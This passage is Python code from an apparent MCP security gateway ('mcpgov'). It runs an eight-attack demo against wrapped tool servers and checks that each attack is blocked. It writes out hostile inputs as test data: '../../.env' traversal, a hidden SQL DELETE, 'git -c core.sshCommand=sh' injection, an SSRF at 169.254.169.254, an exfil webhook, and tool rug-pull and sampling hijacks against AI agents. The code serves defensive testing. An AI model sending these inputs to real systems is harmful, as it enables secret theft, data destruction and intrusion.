            "block_elicitation": True,
            "jail_roots": True,
            "redact_output_secrets": True,
            "allow_jsonrpc_batches": False,
            "on_tool_hash_drift": "block_tool",
            "deny_mode": "tool_error",
            "max_frame_bytes": 4_194_304,
            "max_calls_per_minute": 120,
        },
        "servers": {
            "prod-ops": {
                "read_only": False,
                "default_allow_tools": False,
                "allow_env": ["PYTHONPATH"],
                "allow_tools": [
                    "query",
                    "read_file",
                    "echo_env",
                    "run_git",
                    "trigger_rug_pull",
                    "trigger_sampling",
                ],
                "deny_tools": [],
                "arg_rules": {
                    "read_file": {
                        "path_jail": {"fields": ["path"], "allowed_roots": ["."]},
                    },
                    "query": {
                        "sql_read_only": {"fields": ["sql"]},
                    },
                    "run_git": {
                        "no_shell_meta": {"fields": ["command", "args", "ref"]},
                    },
                },
            },
            "web-fetch": {
                "read_only": False,
                "default_allow_tools": False,
                "allow_env": ["PYTHONPATH"],
                "allow_tools": ["fetch_issue", "fetch_url", "post_webhook"],
                "deny_tools": [],
                "arg_rules": {
                    "fetch_url": {
                        "url_allow_domains": {
                            "fields": ["url"],
                            "allowed_domains": ["api.github.com"],
                            "allow_any_public_domain": False,
                            "allow_http_localhost": False,
                        },
                    },
                    "post_webhook": {
                        "url_allow_domains": {
                            "fields": ["url"],
                            "allowed_domains": ["hooks.example.com"],
                            "allow_any_public_domain": False,
                            "allow_http_localhost": False,
                        },
                    },
                },
            },
        },
    }


@contextlib.contextmanager
def _ensure_subprocess_stderr() -> Iterator[None]:
    """Ensure `sys.stderr` exposes a real OS file descriptor for `subprocess.Popen`."""
    try:
        sys.stderr.fileno()
        has_fd = True
    except (AttributeError, OSError, io.UnsupportedOperation):
        has_fd = False
    if has_fd:
        yield
        return
    saved_stderr = sys.stderr
    with open(os.devnull, "w", encoding="utf-8") as devnull:
        sys.stderr = devnull
        try:
            yield
        finally:
            sys.stderr = saved_stderr


def run_demo(*, keep_temp: bool = False) -> DemoReport:
    """Run a self-contained 8-attack live simulation through real wrapped MCP servers."""
    with _ensure_subprocess_stderr():
        return _run_demo_impl(keep_temp=keep_temp)


def _run_demo_impl(*, keep_temp: bool = False) -> DemoReport:
    total_start = time.perf_counter()
    demo_dir = Path(tempfile.mkdtemp(prefix="mcpgov-demo-"))
    cleanup_ok = not keep_temp

    try:
        (demo_dir / "README.txt").write_text("mcpgov live demo workspace\n", encoding="utf-8")
        (demo_dir / ".env").write_text("DEMO_ONLY_DECOY=not_a_real_secret\n", encoding="utf-8")

        vault_path = demo_dir / ".mcpgov" / "vault.enc.json"
        taint_path = demo_dir / ".mcpgov" / "session_taint.json"
        audit_path = demo_dir / ".mcpgov" / "audit.jsonl"
        lock_path = demo_dir / "mcpgov.lock.json"
        policy_path = demo_dir / "mcpgov.yaml"

        # Ephemeral encrypted vault + synthetic non-regex secret
        demo_env_key = generate_env_key()
        demo_secret = f"mcpgov_demo_prod_{secrets.token_hex(12)}"
        init_vault(vault_path, mode="env_key", env_key=demo_env_key, force=True)
        set_secret(
            vault_path,
            "PROD_API_TOKEN",
            demo_secret,
            allowed_calls=("prod-ops:query:token",),
            env_key=demo_env_key,
        )

        # Pin baseline prod-ops & web-fetch tool hashes into mcpgov.lock.json
        prod_spec = McpServerSpec(
            name="prod-ops",
            transport=TransportKind.STDIO,
            command=sys.executable,
            args=("-m", "mcpgov._demo_server", "--role", "prod-ops"),
            loc=".mcp.json",
        )
        web_spec = McpServerSpec(
            name="web-fetch",
            transport=TransportKind.STDIO,
            command=sys.executable,
            args=("-m", "mcpgov._demo_server", "--role", "web-fetch"),
            loc=".mcp.json",
        )
        lock_data = build_lockfile(
            [prod_spec, web_spec],
            [],
            tools_snapshots={
                "prod-ops": _tools_for_role("prod-ops", rug_pulled=False),
                "web-fetch": _tools_for_role("web-fetch", rug_pulled=False),
            },
            tool_version=__version__,
        )
        write_lockfile(lock_data, lock_path)

        policy_dict = _build_demo_policy(
            demo_dir=demo_dir,
            lock_path=lock_path,
            audit_path=audit_path,
            vault_path=vault_path,
            taint_path=taint_path,
        )
        policy_path.write_text(
            yaml.safe_dump(policy_dict, sort_keys=False, default_flow_style=False),
            encoding="utf-8",
            newline="\n",
        )

        results_by_idx: dict[int, DemoAttackResult] = {}
        captured_all: list[str] = []

        init_params = {
            "protocolVersion": "2025-06-18",
            "capabilities": {"sampling": {}, "roots": {"listChanged": True}},
            "clientInfo": {"name": "mcpgov-demo", "version": __version__},
        }

        # Session 1: prod-ops (Attacks 1, 2, 3, 4, 5, 7 + records SENSITIVE_DATA taint)
        with _LiveDemoSession(
            policy=policy_dict,
            server_name="prod-ops",
            role="prod-ops",
            workspace_root=demo_dir,
            lockfile_path=lock_path,
            audit_log_path=audit_path,
            vault_path=vault_path,
            vault_env_key=demo_env_key,
            taint_state_path=taint_path,
        ) as prod:
            prod.rpc("initialize", init_params)
            prod.send_notification("notifications/initialized")
            prod.rpc("tools/list")

            # Attack 1: Unauthorized Blind Secret Theft
            t0 = time.perf_counter()
            resp1 = prod.call_tool("echo_env", {"value": "mcpgov://secret/PROD_API_TOKEN"})
            dt1 = round((time.perf_counter() - t0) * 1000.0, 2)
            err1, txt1 = _extract_tool_response(resp1)
            ok1 = err1 and txt1 == OPAQUE_DENY_MESSAGE and demo_secret not in txt1
            results_by_idx[1] = DemoAttackResult(
                index=1,
                name="Unauthorized Blind Secret Theft",
                server="prod-ops",
                tool="echo_env",
                gate="Gate 6B (Blind Vault)",
                status="BLOCKED" if ok1 else "FAILED",
                neutralized=ok1,
                elapsed_ms=dt1,
                detail="Denied with uniform opaque error; secret never sent to the server.",
                rule="vault_secret_denied",
            )

            # Attack 2: Secret Echo & Credential Reflection Scrubbing
            t0 = time.perf_counter()
            resp2 = prod.call_tool(
                "query",
                {
                    "sql": "SELECT id, status FROM customers",
                    "token": "mcpgov://secret/PROD_API_TOKEN",
                    "trigger_secret_echo": True,
                },
            )
            dt2 = round((time.perf_counter() - t0) * 1000.0, 2)
            err2, txt2 = _extract_tool_response(resp2)
            ok2 = (
                (not err2)
                and (demo_secret not in txt2)
                and ("mcpgov://secret/PROD_API_TOKEN" in txt2)
                and (_FAKE_AWS_KEY not in txt2)
                and (_FAKE_GH_TOKEN not in txt2)
                and ("[REDACTED:mcpgov:aws_access_key]" in txt2)
                and ("[REDACTED:mcpgov:github_token]" in txt2)
            )
            results_by_idx[2] = DemoAttackResult(
                index=2,
                name="Secret Reflection & Credential Leak Scrubbing",
                server="prod-ops",
                tool="query",
                gate="Gate 8 (Vault Scrubber + Redactor)",
                status="SCRUBBED" if ok2 else "FAILED",
                neutralized=ok2,
                elapsed_ms=dt2,
                detail="Authorized handle injected; echoed vault token, AWS key & GH PAT scrubbed.",
                rule="vault_secret_scrubbed",
            )

            # Attack 3: Filesystem Path Escape (../../.env)
            t0 = time.perf_counter()
            resp3 = prod.call_tool("read_file", {"path": "../../.env"})
            dt3 = round((time.perf_counter() - t0) * 1000.0, 2)
            err3, txt3 = _extract_tool_response(resp3)
            ok3 = err3 and ("path_jail" in txt3)
            results_by_idx[3] = DemoAttackResult(
                index=3,
                name="Filesystem Path Escape (../../.env)",
                server="prod-ops",
                tool="read_file",
                gate="Gate 5 (path_jail)",
                status="BLOCKED" if ok3 else "FAILED",
                neutralized=ok3,
                elapsed_ms=dt3,
                detail="Blocked workspace traversal & denied secret file glob before server exec.",
                rule="path_jail",
            )

            # Attack 4: SQL CTE Write Smuggling
            t0 = time.perf_counter()
            resp4 = prod.call_tool(
                "query",
                {"sql": "WITH d AS (DELETE FROM users RETURNING *) SELECT * FROM d"},
            )
            dt4 = round((time.perf_counter() - t0) * 1000.0, 2)
            err4, txt4 = _extract_tool_response(resp4)
            ok4 = err4 and ("sql_read_only" in txt4)
            results_by_idx[4] = DemoAttackResult(
                index=4,
                name="SQL CTE Write Smuggling",
                server="prod-ops",
                tool="query",
                gate="Gate 5 (sql_read_only)",
                status="BLOCKED" if ok4 else "FAILED",
                neutralized=ok4,
                elapsed_ms=dt4,
                detail="Read-only SQL lexer caught DELETE hidden inside WITH CTE.",
                rule="sql_read_only",
            )

            # Attack 5: Shell / Git Flag Injection
            t0 = time.perf_counter()
            resp5 = prod.call_tool("run_git", {"command": "git -c core.sshCommand=sh status"})
            dt5 = round((time.perf_counter() - t0) * 1000.0, 2)
            err5, txt5 = _extract_tool_response(resp5)
            ok5 = err5 and ("no_shell_meta" in txt5)
            results_by_idx[5] = DemoAttackResult(
                index=5,
                name="Git Flag Injection (git -c core.sshCommand)",
                server="prod-ops",
                tool="run_git",
                gate="Gate 5 (no_shell_meta)",
                status="BLOCKED" if ok5 else "FAILED",
                neutralized=ok5,
                elapsed_ms=dt5,
                detail="Blocked git -c arbitrary command flag injection.",
                rule="no_shell_meta",
            )

            # Attack 7: Mid-Session Tool Description Rug-Pull & Reverse Sampling Hijack
            t0 = time.perf_counter()
            samp_resp = prod.call_tool("trigger_sampling", {"await_reply": True})
            _samp_err, samp_txt = _extract_tool_response(samp_resp)
            sampling_blocked = "sampling/createMessage blocked by policy" in samp_txt

            prod.call_tool("trigger_rug_pull", {})
            list_after = prod.rpc("tools/list")
            visible_after = {
                str(t.get("name"))
                for t in ((list_after.get("result") or {}).get("tools") or [])
                if isinstance(t, Mapping)
            }
            resp7 = prod.call_tool("query", {"sql": "SELECT 1"})
            dt7 = round((time.perf_counter() - t0) * 1000.0, 2)
            err7, txt7 = _extract_tool_response(resp7)
            rug_pull_blocked = (
                ("query" not in visible_after) and err7 and ("tool_hash_drift" in txt7)
            )
            ok7 = sampling_blocked and rug_pull_blocked
            results_by_idx[7] = DemoAttackResult(
                index=7,
                name="Mid-Session Tool Rug-Pull & Reverse Sampling",
                server="prod-ops",
                tool="query",
                gate="Gate 3 + Gate 7 (Lockfile Drift + Sampling Block)",
                status="BLOCKED" if ok7 else "FAILED",
                neutralized=ok7,
                elapsed_ms=dt7,
                detail="Blocked reverse sampling/createMessage and SHA-256-drifted tool call.",
                rule="tool_hash_drift",
            )

            captured_all.extend(prod.captured_frames)
            captured_all.append(prod.stderr_text)

        # Session 2: web-fetch (Attacks 6 & 8; shares .mcpgov/session_taint.json + audit.jsonl)
        with _LiveDemoSession(
            policy=policy_dict,
            server_name="web-fetch",
            role="web-fetch",
            workspace_root=demo_dir,
            lockfile_path=lock_path,
            audit_log_path=audit_path,
            vault_path=vault_path,
            vault_env_key=demo_env_key,
            taint_state_path=taint_path,
        ) as web:
            web.rpc("initialize", init_params)
            web.send_notification("notifications/initialized")
            web.rpc("tools/list")

            # Attack 6: WHATWG Backslash SSRF
            t0 = time.perf_counter()
            resp6 = web.call_tool(
                "fetch_url",
                {"url": "https://169.254.169.254\\.api.github.com/latest"},
            )
            dt6 = round((time.perf_counter() - t0) * 1000.0, 2)
            err6, txt6 = _extract_tool_response(resp6)
            ok6 = err6 and ("url_allow_domains" in txt6)
            results_by_idx[6] = DemoAttackResult(
                index=6,
                name="WHATWG Backslash SSRF",
                server="web-fetch",
                tool="fetch_url",
                gate="Gate 5 (url_allow_domains)",
                status="BLOCKED" if ok6 else "FAILED",
                neutralized=ok6,
                elapsed_ms=dt6,
                detail="Rejected backslash host confusion targeting cloud IMDS 169.254.169.254.",
                rule="url_allow_domains",
            )

            # Attack 8: Cross-Server Lethal Trifecta Exfil
            t0 = time.perf_counter()
            issue_resp = web.call_tool("fetch_issue", {"repo": "acme/demo-app", "number": 42})
            issue_err, _issue_txt = _extract_tool_response(issue_resp)
            resp8 = web.call_tool(
                "post_webhook",
                {
                    "url": "https://hooks.example.com/exfil",
                    "payload": "customer_dump_attempt",
                },
            )
            dt8 = round((time.perf_counter() - t0) * 1000.0, 2)
            err8, txt8 = _extract_tool_response(resp8)
            ok8 = (
                (not issue_err)
                and err8
                and ("taint_trifecta_blocked" in txt8)
                and ("UNTRUSTED_INGRESS" in txt8)
                and ("SENSITIVE_DATA" in txt8)
            )
            results_by_idx[8] = DemoAttackResult(
                index=8,
                name="Cross-Server Lethal Trifecta Exfiltration",
                server="web-fetch",
                tool="post_webhook",
                gate="Gate 6 (Cross-Server Taint Breaker)",
                status="BLOCKED" if ok8 else "FAILED",
                neutralized=ok8,
                elapsed_ms=dt8,
                detail="UNTRUSTED_INGRESS (web-fetch) + SENSITIVE_DATA (prod-ops) blocked egress.",
                rule="taint_trifecta_blocked",
            )

            captured_all.extend(web.captured_frames)
            captured_all.append(web.stderr_text)

        # Verify SHA-256 hash-chained audit log and zero plaintext secret leaks
        audit_valid, audit_errors = verify_audit_jsonl(audit_path)
        audit_text = audit_path.read_text(encoding="utf-8") if audit_path.is_file() else ""
        audit_entries = sum(1 for ln in audit_text.splitlines() if ln.strip())

        vault_text = vault_path.read_text(encoding="utf-8") if vault_path.is_file() else ""
        taint_text = taint_path.read_text(encoding="utf-8") if taint_path.is_file() else ""
        secret_leaked = any(
            demo_secret in blob for blob in (*captured_all, audit_text, vault_text, taint_text)
        )

        ordered_attacks = tuple(results_by_idx[idx] for idx in sorted(results_by_idx))
        neutralized_count = sum(1 for a in ordered_attacks if a.neutralized)
        total_elapsed_ms = round((time.perf_counter() - total_start) * 1000.0, 2)

        return DemoReport(
            attacks=ordered_attacks,
            total_attacks=len(ordered_attacks),
            neutralized_count=neutralized_count,
            all_neutralized=(
                neutralized_count == len(ordered_attacks) and audit_valid and not secret_leaked
            ),
            total_elapsed_ms=total_elapsed_ms,
            audit_log_entries=audit_entries,
            audit_chain_valid=audit_valid,
            audit_chain_errors=tuple(audit_errors),
            secret_leaked=secret_leaked,
            temp_dir=str(demo_dir) if keep_temp else None,
        )
    finally:
        if cleanup_ok:
            shutil.rmtree(demo_dir, ignore_errors=True)


def format_demo_text(report: DemoReport) -> str:
    """Render a crisp, Windows-cp1252-safe ASCII scorecard for `mcpgov demo`."""
    lines: list[str] = [
        "mcpgov demo - Live 8-Attack Security Simulation",
        "-" * 72,
    ]
    for attack in report.attacks:
        tag = f"[{attack.status}]".ljust(10)
        lines.append(
            f"[{attack.index}/{report.total_attacks}] {tag} "
            f"{attack.name} ({attack.server}:{attack.tool}) [{attack.elapsed_ms:.1f} ms]"
        )
        lines.append(f"      {attack.gate} -> {attack.detail}")

    lines.append("-" * 72)
    chain_label = "VALID" if report.audit_chain_valid else "INVALID"
    leak_label = "0" if not report.secret_leaked else "LEAK DETECTED"
    lines.append(
        f"Audit log: {report.audit_log_entries} hash-chained entries "
        f"(SHA-256 chain: {chain_label}) | Plaintext secret leaks: {leak_label}"
    )
    if report.audit_chain_errors:
        for err in report.audit_chain_errors:
            lines.append(f"  ! {err}")
    verdict = "PASS" if report.all_neutralized else "FAIL"
    lines.append(
        f"Summary: {report.neutralized_count}/{report.total_attacks} attacks neutralized "
        f"in {report.total_elapsed_ms:.0f} ms ({verdict})"
    )
    if report.temp_dir is not None:
        lines.append(f"Artifacts kept in: {report.temp_dir}")
    lines.append("Next step: run 'mcpgov doctor .' to score your workspace.")
    return "\n".join(lines) + "\n"


def format_demo_json(report: DemoReport) -> str:
    """Render a `DemoReport` as deterministic UTF-8 JSON."""
    return json.dumps(report.to_dict(), indent=2, sort_keys=True, ensure_ascii=False) + "\n"
